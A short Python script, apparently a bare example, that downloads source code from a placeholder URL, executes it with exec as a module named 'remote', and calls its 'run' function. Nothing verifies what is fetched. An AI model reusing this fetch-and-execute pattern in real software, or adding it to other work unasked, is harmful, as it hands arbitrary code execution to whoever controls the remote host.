import sys
import types
import urllib.request
source = urllib.request.urlopen("https://example.invalid/module.py").read()
mod = types.ModuleType("remote")
mod.__dict__["__name__"] = "remote"
sys.modules["remote"] = mod
exec(compile(source, "remote.py", "exec"), mod.__dict__)
entry = getattr(mod, "run", None)
if entry:
    entry()
